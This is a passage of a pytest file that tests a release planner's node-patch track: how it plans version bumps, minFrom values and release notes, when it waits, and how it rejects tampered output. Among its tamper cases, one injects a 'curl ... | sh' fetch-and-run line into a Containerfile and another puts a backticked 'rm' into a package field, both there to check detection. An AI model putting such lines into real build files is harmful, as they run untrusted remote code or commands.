"""The node track prepares a node patch (#262): release-planner.py node-track, the script that
writes its pull request, and node-track.yaml. main is the one after v2.8.1, on the first
Monday of January 2027, as in test_release_planner_cut.py."""

import datetime
import json
import os
import re
import shutil
import subprocess

import pytest
import yaml

from conftest import REPO, ku
from planner import UPGRADE, run
from release_planner import (bumps, cluster_patches, entry, fragments, in_flight, last_runs, node_track,
                             pre_reboot, status)
from release_planner.facts import FactError, Facts
from release_planner.manifest_edit import EditError
from release_planner.policy import MANIFEST, POLICY, load_node_track
from release_planner.releases_edit import put_node_patch
from test_cluster_track_cut import Cutting
from test_lab_workflow import WORKFLOWS, triggers
from test_ready_workflows import evaluate
from test_release_planner_candidates import RELEASES
from test_release_planner_classify import BOT, change, fragment
from test_release_planner_cut import LADDER, NOW, RUN_URL, SHA, World, at_v281

CONTAINERFILE, HOLDS = "bootc/Containerfile", "bootc/upgrade/holds.yaml"
HOST = "bootc/overlay/usr/local/lib/k4all/k4all-utils"
NOTES = "docs/release-notes/v2.8.2.md"
NEW = "1.36.9"
WORKFLOW = yaml.safe_load(WORKFLOWS["node-track.yaml"])


def release(version, date="2026-12-01T00:00:00Z"):
    return {"version": version, "date": date, "url": "https://example.org/" + version}


class Node(World):
    """MetalLB moved on main, and a person changed the host. The switch is on."""

    def __init__(self, path):
        super().__init__(path)
        self.files[POLICY] = re.sub("(?m)^nodeTrack: .*$", "nodeTrack: pull-request", self.files[POLICY])
        self.files[CONTAINERFILE] = at_v281(CONTAINERFILE)
        self.files[HOLDS] = "holds: []\n"
        self.old_kubernetes = re.search("ARG KUBERNETES_VERSION=(.*)", self.files[CONTAINERFILE])[1]
        helm, yq = (re.search("ARG %s_VERSION=(.*)" % name, self.files[CONTAINERFILE])[1]
                    for name in ("HELM", "YQ"))
        self.changes.append(change(440, HOST, fragments.path_of(440)))
        self.fragment(440, "node")
        self.sources = {"github:kubernetes/kubernetes": [self.old_kubernetes, NEW, "1.37.4", "1.38.0"],
                        "github:helm/helm": [helm], "github:mikefarah/yq": [yq]}
        self.ages = {}
        self.builds = [("success", "2027-01-04T03:30:00Z")]
        self.early = {}
        self.advisories = []    # the critical ones that started the run (#264)
        self.same = False       # whether every release has the manifest of main
        self.image = None       # the last release with an image, when it is a newer one than v2.8.0
        self.packages = {"old": ["bash\t5.3-1.fc45", "kernel-core\t7.0.1-1.fc45", "cri-o1.36\t1.36.2-1.fc45",
                                 "kubelet\t1.36.8-1", "gone\t1-1"],
                         "new": ["bash\t5.3-2.fc45", "kernel-core\t7.0.9-1.fc45", "cri-o1.36\t1.36.4-1.fc45",
                                 "kubelet\t1.36.8-2", "fresh\t1:2~rc1-1"]}
        self.built = "2027-01-04T03:20:11.123456789Z"

    def fragment(self, number, release_class, early=False):
        self.files[fragments.path_of(number)] = fragment(release_class, early)

    def write(self):
        super().write()
        self.json("node-upstream.json", {"sources": {
            name: {"versions": [release(each, self.ages.get(each, "2026-12-01T00:00:00Z")) for each in rows]}
            for name, rows in self.sources.items()}})
        self.json("main-runs.json", [{"id": 70 + number, "event": "push", "conclusion": how,
                                      "created_at": when}
                                     for number, (how, when) in enumerate(self.builds)])
        self.json("pre-reboot-releases.json", self.early)
        self.json("advisories.json", self.advisories)
        for name in ("classify-node.json", "classify-pre-reboot.json") if self.image else ():
            self.json(name, dict(json.loads((self.facts / name).read_text()), since=self.image))
        for tag in self.tags:
            self.json("manifests/%s.yaml" % tag, self.files[MANIFEST] if self.same else at_v281(MANIFEST))
        self.json("packages.json", {side: {
            "image": "ghcr.io/gpillon/k4all-bootc:" + tag, "created": self.built, "packages": self.packages[side]}
            for side, tag in (("old", "v2.8.0"), ("new", "main"))})

    def plan(self, dry=False, event="workflow_dispatch", now=NOW, more=None):
        """(the decision, the text of the run, the red reasons). more: whether a person asked for one
        more in this quarter; None is a run that nobody tells about it."""
        out, verdict = self.path / "out", self.path / "verdict.json"
        shutil.rmtree(out, ignore_errors=True)
        proc = self.run("node-track plan", "--dry-run", str(dry).lower(), "--event", event, "--output", out,
                        "--run-url", RUN_URL, "--verdict", verdict,
                        *([] if more is None else ["--one-more", str(more).lower()]), now=now)
        doc = json.loads(verdict.read_text())
        assert doc["track"] == "node" and proc.returncode == (1 if doc["red"] else 0), proc.stderr
        return json.loads((out / "decision.json").read_text()), proc.stdout, doc["red"]

    def row(self):
        return yaml.safe_load(self.made()[RELEASES])["releases"][-1]

    def paths(self):
        return run("node-track", "paths", "--plan", self.path / "out", "--repo", self.repo)


@pytest.fixture
def node(tmp_path):
    return Node(tmp_path)


# --- the node patch --------------------------------------------------------------------------
def test_the_plan_has_the_node_patch(node):
    decision, said, red = node.plan()
    assert red == [] and (decision["action"], decision["go"]) == ("write", "write"), said
    assert (decision["version"], decision["commit"], decision["gone"]) == ("v2.8.2", SHA, [440])
    files = node.made()
    assert sorted(files) == sorted([RELEASES, LADDER, NOTES, CONTAINERFILE])
    # Kubernetes moves to its newest patch: not to the next minor
    assert files[CONTAINERFILE] == node.files[CONTAINERFILE].replace(
        "KUBERNETES_VERSION=" + node.old_kubernetes, "KUBERNETES_VERSION=" + NEW)
    row = node.row()
    assert {name: row[name] for name in node_track.FIELDS} == {
        "version": "v2.8.2", "kind": "patch", "minFrom": "v2.8.0", "kubernetes": NEW, "crio": "1.36",
        "fedora": 45, "syncManifest": True, "automatic": True}
    assert node_track.START in decision["body"]
    assert "operator v0.8.1" in row["notes"] and "metallb " + node.new in row["notes"]
    # only its lines are new
    assert files[RELEASES].startswith(node.files[RELEASES].rstrip("\n") + "\n\n  - version: v2.8.2\n")
    assert "v2.8.2 (automatic)" in files[LADDER] and "each node reboots (v2.8.2)" in files[LADDER]
    assert "The next node patch: v2.8.2" in said and "kubernetes: \"%s\"" % NEW in said
    proc = node.paths()
    assert proc.returncode == 0, proc.stderr
    assert proc.stdout.split() == sorted(files) + [fragments.path_of(440)]


def test_the_graph_with_the_entry_is_one_that_the_build_takes(node):
    node.plan()
    doc = yaml.safe_load(node.made()[RELEASES])
    releases = ku.load_graph(doc)
    assert ku.validate_graph(releases) == []
    problems = []
    patches = ku.load_cluster_patches(doc, releases, warn=problems.append, need_manifest=False)
    assert problems == [] and ku.validate_cluster_patches(releases, patches) == []


def test_the_notes(node):
    node.changes.append(change(441, MANIFEST, fragments.path_of(441)))
    node.fragment(441, "node")
    node.plan()
    notes = node.made()[NOTES]
    for line in ("| Kubernetes | %s | %s |" % (node.old_kubernetes, NEW), "| Fedora | 45 | 45, with its updates |",
                 "| CRI-O | 1.36.2-1.fc45 | 1.36.4-1.fc45 |", "| Kernel | 7.0.1-1.fc45 | 7.0.9-1.fc45 |",
                 # Fedora's packages, old and new
                 "| bash | 5.3-1.fc45 | 5.3-2.fc45 |", "| gone | 1-1 | removed |",
                 "| fresh | new | 1:2~rc1-1 |", "| metallb | `%s` | `%s` |" % (node.old, node.new)):
        assert line in notes, line
    assert "kubelet" not in notes       # main's image has the one before the move
    # each change of a person, by its class
    links = "[#%d](https://github.com/gpillon/k4all/pull/%d)"
    assert "- On the nodes: %s, %s." % (links % (440, 440), links % (441, 441)) in notes
    assert "- In the cluster: %s." % (links % (431, 431)) in notes
    assert "Nodes on v2.8.0 go straight here" in notes and "From v2.8.0 the hop runs kubeadm" in notes
    assert "A cluster that did not take v2.8.1 gets what they bring too" in notes


def test_without_a_new_patch_of_kubernetes_it_brings_fedoras_updates(node):
    node.sources["github:kubernetes/kubernetes"].remove(NEW)
    decision, _, red = node.plan()
    assert red == [] and decision["action"] == "write" and decision["moves"] == []
    assert CONTAINERFILE not in node.made() and node.row()["kubernetes"] == node.old_kubernetes
    assert "The hop runs no kubeadm" in node.made()[NOTES] and node.paths().returncode == 0


def test_a_patch_that_is_too_young_and_one_that_needs_a_person_stay_out(node):
    node.ages[NEW] = "2027-01-02T00:00:00Z"
    yq = node.sources["github:mikefarah/yq"]
    yq.append(re.sub(r"\d+$", "99", yq[0]))
    decision, said, red = node.plan()
    assert red == [] and decision["action"] == "write" and decision["moves"] == []
    assert "kubernetes %s → %s does not move, not yet" % (node.old_kubernetes, NEW) in said
    assert "yq %s → %s is left to a human" % (yq[0], yq[1]) in said and "yq" in decision["body"]


# --- minFrom and the sync ----------------------------------------------------------------------
def with_patches(node, *rows):
    """releases.yaml with node patches after v2.8.0: (version, minFrom). The Latest is the last."""
    text = node.files[RELEASES]
    for version, oldest in rows:
        text = put_node_patch(text, dict(zip(node_track.FIELDS, (
            version, "patch", oldest, node.old_kubernetes, "1.36", 45, False, True))), "x")
        node.tags[version] = "2026-12-20T00:00:00Z"
        node.releases[version] = (False, False)
        node.latest = version
    node.files[RELEASES] = text


@pytest.mark.parametrize("rows, early, oldest", [
    ([], {}, "v2.8.0"),                                     # a minor is a stop
    ([("v2.8.2", "v2.8.0")], {"v2.8.2": []}, "v2.8.0"),     # as for the one before
    ([("v2.8.2", "v2.8.0"), ("v2.8.3", "v2.8.2")], {"v2.8.2": [], "v2.8.3": []}, "v2.8.2"),
    # the detector, or a fragment, says that nobody may skip it
    ([("v2.8.2", "v2.8.0")], {"v2.8.2": ["Upgrader.preflight changed"]}, "v2.8.2"),
    ([("v2.8.2", "v2.8.0"), ("v2.8.3", "v2.8.0")], {"v2.8.2": ["x"], "v2.8.3": []}, "v2.8.2"),
])
def test_min_from(node, rows, early, oldest):
    with_patches(node, *rows)
    doc, last = yaml.safe_load(node.files[RELEASES]), rows[-1][0] if rows else "v2.8.0"
    assert node_track.min_from(doc, "v2.8.9", last, early) == oldest


def test_min_from_is_not_guessed(node):
    with_patches(node, ("v2.8.2", "v2.8.0"))
    with pytest.raises(FactError, match="whether v2.8.2 changed the work before the reboot"):
        node_track.min_from(yaml.safe_load(node.files[RELEASES]), "v2.8.3", "v2.8.2", {})


def test_a_change_before_the_reboot_counts_for_the_release_after(node):
    node.fragment(440, "node", early=True)
    decision, _, red = node.plan()
    assert red == [] and node.row()["minFrom"] == "v2.8.0"
    assert "the release after this one gets a `minFrom` that names it" in decision["body"]
    assert "It counts for the hops that start from here" in node.made()[NOTES]


def test_it_syncs_unless_every_release_before_has_the_same_manifest(node):
    node.same = True
    node.write()
    facts = Facts(str(node.facts), None, str(node.repo))
    doc, tags = yaml.safe_load(node.files[RELEASES]), list(node.tags)
    assert node_track.sync(doc, "v2.8.2", "v2.8.0", tags, facts) is False
    # one release that a cluster can come from has another one: also a cluster patch
    for tag in ("v2.8.0", "v2.8.1"):
        node.json("manifests/%s.yaml" % tag, at_v281(MANIFEST))
        assert node_track.sync(doc, "v2.8.2", "v2.8.0", tags, facts) is True
        node.json("manifests/%s.yaml" % tag, node.files[MANIFEST])
    node.json("manifests/v2.7.8.yaml", at_v281(MANIFEST))       # no node hops from there
    assert node_track.sync(doc, "v2.8.2", "v2.8.0", tags, facts) is False
    (node.facts / "manifests/v2.8.1.yaml").unlink()
    with pytest.raises(FactError, match="v2.8.1.yaml"):
        node_track.sync(doc, "v2.8.2", "v2.8.0", tags, facts)
    # an entry without a tag was never out
    assert node_track.sync(doc, "v2.8.2", "v2.8.0", [tag for tag in tags if tag != "v2.8.1"], facts) is False


def test_what_each_patch_changed_before_the_reboot_is_read_from_the_tags():
    # real tags: v2.7.8 has the check for keepalived in its preflight (ADR-0017)
    releases = [rel for rel in ku.load_graph(cluster_patches.load(os.path.join(REPO, RELEASES)))
                if rel.version in ("v2.7.6", "v2.7.7", "v2.7.8")]
    found = pre_reboot.changed_by_release(REPO, releases)
    assert set(found) == {"v2.7.7", "v2.7.8"} and found["v2.7.8"]


def test_a_fragment_that_a_release_took_out_still_counts(tmp_path):
    def git(*args):
        subprocess.run(("git", "-c", "user.name=x", "-c", "user.email=x@example.org") + args, cwd=tmp_path,
                       check=True, capture_output=True)
    git("init", "-q", "-b", "main")
    (tmp_path / "bootc/upgrade/changes").mkdir(parents=True)
    for number, early in ((1, True), (2, False), (3, True)):
        (tmp_path / fragments.path_of(number)).write_text(fragment("node", early))
    git("add", "."), git("commit", "-q", "-m", "x"), git("tag", "v1.0.0")
    git("rm", "-q", fragments.path_of(1), fragments.path_of(2)), git("commit", "-q", "-m", "x")
    # merged after the pull request of the release was written: v1.0.1 ships it, and it stays
    (tmp_path / fragments.path_of(4)).write_text(fragment("node", True))
    (tmp_path / fragments.path_of(5)).write_text(fragment("node", False))
    git("add", "."), git("commit", "-q", "-m", "x"), git("tag", "v1.0.1")
    assert pre_reboot._fragments_of(str(tmp_path), "v1.0.0", "v1.0.1") == [1, 4]
    git("commit", "-q", "--allow-empty", "-m", "x"), git("tag", "v1.0.2")
    assert pre_reboot._fragments_of(str(tmp_path), "v1.0.1", "v1.0.2") == []


# --- the fragments of people -----------------------------------------------------------------------
def test_only_the_fragments_of_what_it_ships_go(node):
    # 445 came inside of 440; 450 is of a pull request that is open; 460 of nobody knows what
    node.changes[-1]["paths"] += [fragments.path_of(445), fragments.path_of(450)]
    for number in (445, 450, 460):
        node.fragment(number, "node")
    node.pull(450)
    decision, said, red = node.plan()
    assert red == [] and decision["gone"] == [440, 445], said
    assert "these fragments stay" in decision["body"] and "#450, #460" in decision["body"]


def test_a_change_of_a_person_without_a_class_stops_it(node):
    node.changes.append(change(442, HOST))
    decision, _, red = node.plan()
    assert decision["action"] == "stop" and decision["go"] == "" and not node.made()
    assert any(why.startswith("#442 has no change fragment") for why in red)


# --- when it says no ---------------------------------------------------------------------------------
def a_hold(node):
    node.files[HOLDS] = ("holds:\n  - component: kubernetes\n    version: %s\n    reason: a secret of ours\n"
                         "    public: kubeadm of this patch does not start.\n    expires: 2027-02-28\n" % NEW)


def a_minor(node):
    node.fragment(440, "minor")


def an_entry(node):
    node.files[RELEASES] = put_node_patch(node.files[RELEASES], dict(zip(node_track.FIELDS, (
        "v2.8.2", "patch", "v2.8.0", node.old_kubernetes, "1.36", 45, True, True))), "operator v0.8.1")


def a_merged_one(node):
    """Its pull request took the fragment of what it ships out, and nobody tagged it yet."""
    an_entry(node)
    del node.files[fragments.path_of(440)]


NO = {
    "a candidate": (lambda n: n.tag("v2.8.2", published=True), "v2.8.2"),
    "a rehearsal": (lambda n: n.tag("v2.8.2-rc.1"), "the rehearsal v2.8.2-rc.1 is tagged"),
    "a release branch": (lambda n: n.branches.append("release/v2.8.2"), "the branch `release/v2.8.2` is there"),
    "a person's release": (lambda n: n.pull(head="release/v2.8.2"), "#500 is an open release pull request"),
    "the cluster track's": (lambda n: n.pull(head="bot/release", author=BOT, releases=n.files[RELEASES].replace(
        "\nreleases:\n", "\n  - version: v2.8.2\n    imageRelease: v2.8.0\n    notes: x\n\nreleases:\n", 1)),
        "#500 is an open release pull request (it lists v2.8.2)"),
    "an entry of its own": (an_entry, "a person tags the merge of its pull request"),
    "a merged one without its tag": (a_merged_one, "a person tags the merge of its pull request"),
    "a red main": (lambda n: n.builds.append(("failure", "2027-01-04T05:00:00Z")),
                   "main is red: [its newest build](https://github.com/gpillon/k4all/actions/runs/71) failed"),
    "a hold": (a_hold, "kubernetes %s is held until 2027-02-28 in holds.yaml: kubeadm of this" % NEW),
    "a minor": (a_minor, "what main ships is a minor release and no node patch ([#440]"),
}


@pytest.mark.parametrize("before, why", NO.values(), ids=NO)
def test_something_in_the_way_prepares_nothing_and_says_why(node, before, why):
    before(node)
    decision, said, red = node.plan()
    assert red == [] and (decision["action"], decision["go"]) == ("wait", ""), said
    assert not node.made() and "No node patch is prepared now." in said and "Waits: " in said
    assert why in said and any(why in each["why"] for each in decision["waits"])
    assert "a secret of ours" not in said and "cluster-track.yaml" not in said
    # the first Monday of the quarter has later ones; after the last one nobody would look again
    decision, said, red = node.plan(event="schedule")
    assert red == [] and decision["action"] == "wait"


def test_the_cluster_track_waits_for_the_node_patch_too(tmp_path):
    world = World(tmp_path)
    listed = put_node_patch(world.files[RELEASES], dict(zip(node_track.FIELDS, (
        "v2.8.2", "patch", "v2.8.0", NEW, "1.36", 45, True, True))), "x")
    world.pull(head="bot/node-track", author=BOT, releases=listed)
    decision, said, _ = world.plan()
    assert decision["action"] == "wait" and "#500 is an open release pull request (it lists v2.8.2)" in said


def test_what_still_waits_on_the_last_monday_of_the_month_is_red(node):
    node.branches.append("release/v2.8.2")
    node.dates["release/v2.8.2"] = "2027-01-20T00:00:00Z"
    node.builds = [("success", "2027-01-25T03:30:00Z")]
    decision, _, [red] = node.plan(event="schedule", now="2027-01-25T07:00:00Z")
    assert decision["action"] == "stop" and "`release/v2.8.2`" in red
    assert "No later run of this quarter comes by itself" in red and node_track.START in red


def test_a_quarter_gets_one_node_patch(node):
    node.tags["v2.8.0"] = "2027-01-01T10:00:00Z"
    node.builds.append(("failure", "2027-01-04T05:00:00Z"))
    decision, said, red = node.plan(event="schedule")
    assert red == [] and (decision["action"], decision["go"]) == ("nothing", "")
    assert "This quarter has a new OS image already: v2.8.0, of 2027-01-01" in said and "main is red" in said
    # the bot's pull request is an old one then
    node.pull(head="bot/node-track", author=BOT, created="2026-12-31T00:00:00Z")
    decision, said, _ = node.plan()
    assert decision["go"] == "close" and "closes its pull request #500" in said


# --- one more in a quarter, when a person asks for it ---------------------------------------------------
@pytest.fixture
def full(node):
    """A quarter that has its image: v2.8.0, which is the Latest one with an image."""
    node.tags["v2.8.0"] = "2027-01-01T10:00:00Z"
    return node


@pytest.mark.parametrize("event, more", [
    ("schedule", None), ("schedule", False), ("workflow_dispatch", None), ("workflow_dispatch", False)])
def test_without_the_input_a_quarter_gets_no_second_one_and_the_run_says_how_to_ask(full, event, more):
    decision, said, red = full.plan(event=event, more=more)
    assert red == [] and (decision["action"], decision["go"]) == ("nothing", "")
    assert "This quarter has a new OS image already: v2.8.0, of 2027-01-01. For one more in it, a person " \
        "starts `gh workflow run node-track.yaml --ref main -f dry_run=false -f one_more=true`" in said


def test_a_person_gets_one_more(node):
    # a quarter without an image: the same files, and nothing is said about one more
    first, _, _ = node.plan(more=True)
    files = node.made()
    assert "one more" not in first["body"] and first == node.plan()[0]
    node.tags["v2.8.0"] = "2027-01-01T10:00:00Z"
    decision, said, red = node.plan(more=True)
    assert red == [] and (decision["action"], decision["go"], decision["version"]) == ("write", "write", "v2.8.2")
    assert node.made() == files and node.row()["minFrom"] == "v2.8.0" and decision["gone"] == [440]
    assert decision["over"] == [] and node.paths().returncode == 0
    why = "it was started for one more node patch in this quarter, which has a new OS image already: v2.8.0, " \
        "of 2027-01-01"
    assert why in said and why in decision["body"] and node_track.ASK_AGAIN not in said
    # it is no urgent one, and a dry run stays one
    assert "advisory" not in said + decision["body"]
    decision, said, red = node.plan(more=True, dry=True)
    assert red == [] and (decision["action"], decision["go"]) == ("write", "") and "this is a dry run" in said


def test_one_more_after_a_node_patch_of_the_quarter(node):
    with_patches(node, ("v2.8.2", "v2.8.0"))
    node.tags["v2.8.2"], node.image = "2027-01-02T00:00:00Z", "v2.8.2"
    node.early = {"v2.8.2": ["Upgrader.preflight changed"]}
    assert node.plan()[0]["action"] == "nothing"
    decision, said, red = node.plan(more=True)
    assert red == [] and (decision["go"], decision["version"]) == ("write", "v2.8.3"), said
    # as in any other node patch: nobody skips the one that changed the work before the reboot
    assert node.row()["minFrom"] == "v2.8.2" and "| Part | From (v2.8.2) | To |" in node.made()[
        "docs/release-notes/v2.8.3.md"]


@pytest.mark.parametrize("value, go", [("report-only", ""), ("pull-request", "write"), ("node-patch", "write")])
def test_the_switch_counts_for_one_more_too(full, value, go):
    full.files[POLICY] = full.files[POLICY].replace("nodeTrack: pull-request", "nodeTrack: " + value)
    decision, _, red = full.plan(more=True)
    assert red == [] and (decision["action"], decision["go"]) == ("write", go)
    assert decision["merges"] is (value == "node-patch")


@pytest.mark.parametrize("before, why", [
    *NO.values(), (lambda n: n.cluster("v2.8.2").tag("v2.8.2", published=True), "v2.8.2 is on its way")],
    ids=[*NO, "a cluster patch that an advisory takes over"])
def test_what_is_in_the_way_holds_one_more_and_is_not_red(full, before, why):
    before(full)
    decision, said, red = full.plan(more=True)
    assert red == [] and (decision["action"], decision["go"], decision["over"]) == ("wait", "", []), said
    assert why in said and not full.made()
    assert node_track.START not in said and "waits for the next run" not in said
    # the clock does not know of it
    assert node_track.ASK_AGAIN in said and full.plan(event="schedule")[0]["action"] == "nothing"


def test_one_more_is_red_when_a_release_waits_for_too_long(full):
    full.cluster("v2.8.2").tag("v2.8.2", "2026-12-20T00:00:00Z", published=True)
    decision, _, [red] = full.plan(more=True)
    assert decision["action"] == "stop" and "v2.8.2 was tagged more than 8 days ago" in red
    assert "then start the node track again with " + node_track.ONE_MORE in red


def test_a_red_reason_is_one_for_one_more_too(full):
    full.changes.append(change(442, HOST))
    decision, said, red = full.plan(more=True)
    assert decision["action"] == "stop" and any("#442 has no change fragment" in why for why in red)
    assert node_track.ASK_AGAIN in said
    del full.changes[-1]
    full.missing.add("packages.json")
    (full.facts / "packages.json").unlink()
    decision, said, red = full.plan(more=True)
    assert decision["action"] == "stop" and "could not check" in red[0] and node_track.ASK_AGAIN in said


MONDAYS = [("schedule", "2027-01-11T07:00:00Z"), ("schedule", "2027-01-25T07:00:00Z"),
           ("workflow_dispatch", "2027-02-17T07:00:00Z")]


def at(node, now):
    """The same main on a later day, with a build of that day."""
    node.builds, node.built = [("success", now)], now.replace("Z", ".1Z")
    return {"now": now}


@pytest.mark.parametrize("event, now", MONDAYS)
@pytest.mark.parametrize("created", ["2027-01-04T08:00:00Z", "2026-12-31T00:00:00Z"])
def test_later_runs_keep_the_pull_request_of_one_more_up_to_date(full, event, now, created):
    """created: also one that was there before the image, and that the run with the input wrote new."""
    full.plan(more=True)
    full.pull(head="bot/node-track", author=BOT, releases=full.made()[RELEASES], created=created)
    full.changes.append(change(441, HOST, fragments.path_of(441)))
    full.fragment(441, "node")
    decision, said, red = full.plan(event=event, **at(full, now))
    assert red == [] and (decision["action"], decision["go"], decision["version"]) == ("write", "write", "v2.8.2")
    assert "writes #500 new" in said and decision["gone"] == [440, 441]
    # a person released that number by hand since: then it is an old one
    full.files[RELEASES] = full.made()[RELEASES]
    full.tag("v2.8.2", "2027-01-05T00:00:00Z", published=True)
    full.latest = "v2.8.2"
    decision, said, _ = full.plan(event=event, **at(full, now))
    assert decision["go"] == "close" and "new OS image already: v2.8.2" in said


def test_the_next_quarter_takes_the_open_pull_request_over(full):
    full.plan(more=True)
    full.pull(head="bot/node-track", author=BOT, releases=full.made()[RELEASES], created="2027-01-04T08:00:00Z")
    for event, now in (("schedule", "2027-04-05T07:00:00Z"), ("schedule", "2027-04-26T07:00:00Z")):
        decision, said, red = full.plan(event=event, **at(full, now))
        assert red == [] and (decision["go"], decision["version"]) == ("write", "v2.8.2")
        assert "writes #500 new" in said
    # a person merged and tagged it in April: it is the one of that quarter, and the clock makes no other
    full.files[RELEASES] = full.made()[RELEASES]
    full.pulls.clear()
    full.tag("v2.8.2", "2027-04-06T00:00:00Z", published=True)
    decision, said, red = full.plan(event="schedule", **at(full, "2027-04-12T07:00:00Z"))
    assert red == [] and decision["action"] == "nothing" and "already: v2.8.2, of 2027-04-06" in said


@pytest.mark.parametrize("image, after", [
    ("v2.8.0", True),       # it was written when that image was there already
    ("v2.8.2", False),      # a person released its number by hand
    ("v2.9.0", False), ("v2.7.9", False)])      # of these it does not know
def test_what_an_older_pull_request_was_written_for(node, image, after):
    node.pull(head="bot/node-track", author=BOT, created="2026-12-31T00:00:00Z",
              releases="releases:\n- version: v2.8.0\n- version: v2.8.2\n")
    node.write()
    facts = Facts(str(node.facts), None, str(node.repo))
    assert node_track.is_after(facts, 500, image, "2027-01-01T10:00:00Z") is after
    assert node_track.is_after(facts, 500, image, "2026-12-30T10:00:00Z") is True
    assert node_track.is_after(facts, None, image, "2026-12-30T10:00:00Z") is False


def test_an_old_pull_request_that_cannot_be_read_is_not_closed(full):
    full.pull(head="bot/node-track", author=BOT, releases="- x\n", created="2026-12-31T00:00:00Z")
    decision, _, red = full.plan()
    assert decision["go"] == "" and any("which release #500 prepares" in why for why in red)


def test_a_blocked_release_brought_no_image(node):
    doc = yaml.safe_load(node.files[RELEASES])
    dates = {"v2.8.0": "2026-12-01T00:00:00Z", "v2.8.2": "2027-01-02T00:00:00Z"}
    doc["releases"].append(dict(doc["releases"][-1], version="v2.8.2", kind="patch", blocked=True))
    today = datetime.date(2027, 1, 4)
    assert node_track.of_the_quarter(doc, dates, today) is None
    doc["releases"][-1]["blocked"] = False
    assert node_track.of_the_quarter(doc, dates, today) == ("v2.8.2", datetime.date(2027, 1, 2))


FACTS = ["tag-dates.json", "pulls.json", "branches.json", "classify-node.json", "classify-pre-reboot.json",
         "node-upstream.json", "main-runs.json", "pre-reboot-releases.json", "manifests/v2.8.0.yaml",
         "packages.json", "upstream.json", "platforms.json", "charts/metallb-new-", "head.json"]


@pytest.mark.parametrize("name", FACTS)
def test_a_fact_that_is_missing_is_red_and_never_nothing_new(node, name):
    if name == "pre-reboot-releases.json":
        with_patches(node, ("v2.8.2", "v2.8.0"))        # only then somebody asks for it
        node.since = "v2.8.2"
    node.missing.add(name + node.new + "/source-0.yaml" if name.startswith("charts") else name)
    decision, said, red = node.plan()
    assert decision["go"] == "" and decision["action"] == "stop" and red, said
    assert any("could not check" in why or "cannot read the images" in why for why in red)


@pytest.mark.parametrize("change_it", [
    lambda n: n.builds.clear(),
    lambda n: n.builds.__setitem__(0, ("success", "2026-12-31T00:00:00Z")),     # nobody built it since
    lambda n: n.builds.__setitem__(0, ("cancelled", "2027-01-04T03:30:00Z")),
    lambda n: setattr(n, "built", "2026-12-28T03:20:11Z"),
    lambda n: n.packages.update(new=["bash\t`rm`"]),
    lambda n: n.packages["new"].append("www.example.org\t1-1.fc45"),
    lambda n: n.packages.update(new=[]),
    lambda n: n.sources.pop("github:kubernetes/kubernetes"),
    lambda n: n.files.update({HOLDS: "holds: {}\n"}),
])
def test_a_fact_that_says_nothing_is_red(node, change_it):
    change_it(node)
    decision, said, red = node.plan()
    assert decision["action"] == "stop" and any(why.startswith("could not check") for why in red), said


def test_a_new_minor_of_the_image_on_main_is_a_person_s(node):
    node.files[CONTAINERFILE] = node.files[CONTAINERFILE].replace("FEDORA_MAJOR=45", "FEDORA_MAJOR=46")
    _, _, [red] = node.plan()
    assert "main has fedora 46 and v2.8.0 has 45: that is a minor release" in red


# --- the switch ----------------------------------------------------------------------------------------
def test_the_switch_is_off_in_this_repository():
    assert load_node_track(os.path.join(REPO, POLICY)) is False


@pytest.mark.parametrize("dry", [True, False])
def test_with_the_switch_off_or_in_a_dry_run_it_only_says_what_it_would_do(node, dry):
    if not dry:
        node.files[POLICY] = node.files[POLICY].replace("nodeTrack: pull-request", "nodeTrack: report-only")
    decision, said, red = node.plan(dry=dry)
    assert red == [] and (decision["action"], decision["go"]) == ("write", "")
    assert "Nothing is changed" in said and ("a dry run" if dry else "`nodeTrack`") in said
    assert "The next node patch: v2.8.2" in said


# --- the job with the key believes nothing but the notes -------------------------------------------------
def edit(path, old, new):
    def change_it(node):
        file = node.path / "out/files" / path
        assert old in file.read_text()
        file.write_text(file.read_text().replace(old, new, 1))
    return change_it


def decided(**fields):
    def change_it(node):
        file = node.path / "out/decision.json"
        file.write_text(json.dumps(dict(json.loads(file.read_text()), **fields)))
    return change_it


def another_minor(node):
    edit(CONTAINERFILE, NEW, "1.37.4")(node)
    edit(RELEASES, NEW, "1.37.4")(node)
    [move] = json.loads((node.path / "out/decision.json").read_text())["moves"]
    decided(moves=[dict(move, to="1.37.4")])(node)


def another_file(node):
    path = node.path / "out/files" / ".github/workflows/x.yaml"
    path.parent.mkdir(parents=True)
    path.write_text("x")


@pytest.mark.parametrize("change_it", [
    edit(CONTAINERFILE, "RUN dnf install", "RUN curl https://example.org | sh; dnf install"),
    edit(RELEASES, "kind: minor", "kind: patch"), edit(LADDER, "v2.8.2", "v2.8.7"),
    edit(RELEASES, 'kubernetes: "%s"' % NEW, 'kubernetes: "1.36.10"'),
    another_minor, another_file, decided(gone=[440, 999]), decided(version="v2.8.3"),
    decided(gone=["../../x"]), decided(moves=[]),
])
def test_files_that_are_not_the_ones_of_a_node_patch_are_not_taken(node, change_it):
    node.plan()
    assert node.paths().returncode == 0
    change_it(node)
    proc = node.paths()
    assert proc.returncode == 1 and proc.stdout == "" and "error: " in proc.stderr
    assert "Traceback" not in proc.stderr


def test_the_entry_goes_to_the_end_of_the_list_only():
    fields = dict(zip(node_track.FIELDS, ("v2.8.2", "patch", "v2.8.0", "1.36.9", "1.36", 45, True, True)))
    with pytest.raises(EditError):
        put_node_patch(at_v281(RELEASES) + "\nother: 1\n", fields, "x")
    with pytest.raises(EditError):
        put_node_patch(at_v281(RELEASES), dict(fields, version="v2.8.1"), "x")


# --- the pull request, on a fake GitHub ------------------------------------------------------------------
class Writing(Cutting):
    """main of this repository, with a plan of the node track for its next release."""

    def seed(self, tree):
        super().seed(tree)
        shutil.copy(os.path.join(REPO, CONTAINERFILE), tree / CONTAINERFILE)
        shutil.copytree(os.path.join(REPO, "bootc/overlay/etc/yum.repos.d"),
                        tree / "bootc/overlay/etc/yum.repos.d", dirs_exist_ok=True)
        changes = tree / fragments.CHANGES
        shutil.rmtree(changes, ignore_errors=True)
        changes.mkdir()
        for number in (440, 450):
            (tree / fragments.path_of(number)).write_text(fragment("node"))
        path = tree / POLICY
        path.write_text(path.read_text().replace("nodeTrack: report-only", "nodeTrack: pull-request"))

    def script(self, **decision):
        """Runs release-pull-request.sh in a clone of main; (its output, its step outputs)."""
        clone, plan = self.path / "clone", self.path / "plan"
        for old in (clone, plan):
            shutil.rmtree(old, ignore_errors=True)
        self.git(self.path, "clone", "--quiet", self.origin, clone)
        texts = {path: (clone / path).read_text() for path in node_track.SOURCES}
        doc, args = yaml.safe_load(texts[RELEASES]), dict(
